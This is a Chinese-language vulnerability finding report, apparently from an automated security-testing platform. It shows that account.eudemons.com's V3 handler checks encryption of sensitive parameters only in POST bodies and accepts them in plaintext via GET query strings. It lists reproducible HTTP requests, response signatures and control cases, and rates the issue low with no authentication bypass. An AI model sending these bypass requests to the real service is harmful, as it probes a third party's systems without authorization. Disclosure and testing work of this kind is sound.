# eudemons account V3 分发器：加密门只校验 POST body，GET 查询串 type-1 参数明文直达业务层

## 结论
`https://account.eudemons.com/V3/Handler/Default.ashx` 的「EncryptionType=1 参数必须 RSA 密文」控制只在 **POST body** 上执行。
同一 `Business`/`Action`，把 type-1 参数搬到 **GET 查询串**，加密门完全不介入，明文直接进入业务层。
前端强制的敏感字段加密可被任意 HTTP 客户端绕过；但门后仍是登录门（20102/10102），**不构成鉴权绕过或账号接管**，定级 low。

## 前置条件
- 匿名即可，无需 Cookie/登录。
- `Referer: https://account.eudemons.com/v3/GetPasswordDirectlyV2.htm`（与前端一致，减少分支）。
- `EncryptionVersion`：当前为 `1742801402`，可取：
  ```
  GET /V3/HandlerEncrypt/Default.ashx?business=Encrypt&action=RequestVersionConfig
  ```
- type-1 参数名清单由服务端协商体给出（`EncryptVersionData` 里的 `ParamsInfo`，40+ 个，含 question、password、url、mobile、mail、accountId、securitycode 等）。

## 控制变量三连（逐条复现）

统一基线：`Business=common&Action=status&EncryptionVersion=1742801402&Rnd=<随机小数>`

### 1) POST body 带 type-1 参数 → 加密门拒
```http
POST /V3/Handler/Default.ashx HTTP/1.1
Host: account.eudemons.com
Content-Type: application/x-www-form-urlencoded
Referer: https://account.eudemons.com/v3/GetPasswordDirectlyV2.htm

Business=common&Action=status&password=abc&Rnd=0.72&EncryptionVersion=1742801402
```
```
HTTP/1.1 200 OK
Content-Length: 4641
{"EncryptVersionData":"[{\"ParamName\":\"question\",\"EncryptionType\":1,...}, ...]"}
```

### 2) 同一参数放 GET 查询串 → 无门，进入业务层
```http
GET /V3/Handler/Default.ashx?Business=common&Action=status&password=abc&Rnd=0.73&EncryptionVersion=1742801402 HTTP/1.1
Host: account.eudemons.com
Referer: https://account.eudemons.com/v3/GetPasswordDirectlyV2.htm
```
```
HTTP/1.1 200 OK
Content-Length: 169
{"Code":20102,"Message":"","CooperatorID":100,"CurrentTime":"/Date(1794277658111-0800)/","IsLogin":false,"IsShowCheckCode":false,"NickName":"","UserId":0,"UserName":""}
```

### 3) 阴性对照：非 type-1 参数放 POST body 也不触发门
```http
POST /V3/Handler/Default.ashx HTTP/1.1
Host: account.eudemons.com
Content-Type: application/x-www-form-urlencoded
Referer: https://account.eudemons.com/v3/GetPasswordDirectlyV2.htm

Business=common&Action=status&foo=bar&Rnd=0.71&EncryptionVersion=1742801402
```
```
HTTP/1.1 200 OK
Content-Length: 169
{"Code":20102,...}
```
→ 门按「body 参数名是否命中全局 type-1 清单」判定，既不是拒绝所有额外参数，也不是按 HTTP 方法判定。

### 4) url 参数同样复现
- `POST body`：`url=http://example.com` → 4641B（门拒）
- `GET query`：`url=http://example.com`（可不带 EV）→ 169B（业务层）

### 5) APK 同款查询式入口存在且可路由
```
GET /v3/handler/?business=usernamecheck&action=check&checkstatus=0&info=admin&EncryptionVersion=1742801402
Host: account.eudemons.com
Referer: https://account.eudemons.com/v3/GetPasswordDirectlyV2.htm
→ HTTP 200, Content-Length: 1
4
```
（路由大小写不敏感；唯一额外条件是 EncryptionVersion。）

## 判据速查
| 现象 | 含义 |
|---|---|
| 200 / ~4641B / 正文含 `EncryptVersionData` 数组 | 加密门拒收（POST body 里的 type-1 参数是明文） |
| 200 / ~169B / 正文 `{"Code":20102,...}` | 已进入业务层（加密门未介入，仅登录门拦下） |
| 200 / 1B 单字符（如 `4`） | 查询式 handler 已路由到业务逻辑 |

## 为什么不是鉴权绕过
门后仍返回 `20102 You need to login to the Customer Service Center, first.` / `10102 Attempts too frequent`，
无匿名业务动作可分叉。影响仅限「强制传输加密控制」失效：敏感字段可以明文出现在 GET URL（也会落进代理/访问日志/浏览器历史/Referer），
所以定级 low，价值在于准确描述该分发器的校验边界，避免再用 POST body 去碰门而误判为「加密门不可绕」。

## 常见失败原因
1. 拿 support.eudemons.com 的响应形态对判据：那边 type-1 明文回 `Code 10299`（~4688B），与本站 4641B `EncryptVersionData` 不同。
2. 漏带 `EncryptionVersion` 或版本号过期。
3. 参数名不在该 `Business/Action` 的参数白名单里，会走别的错误分支。
4. 只测了 POST body 就下「门不可绕」的结论（本条的整点就在方法维度的差异）。

## 来源
finding_id=487，task#13；2026-11-10 02:21–02:26 UTC 执行机 curl 经平台代理实测，38 次请求，原始报文存 `/opt/artex/data/tasks/13/i22572/`。
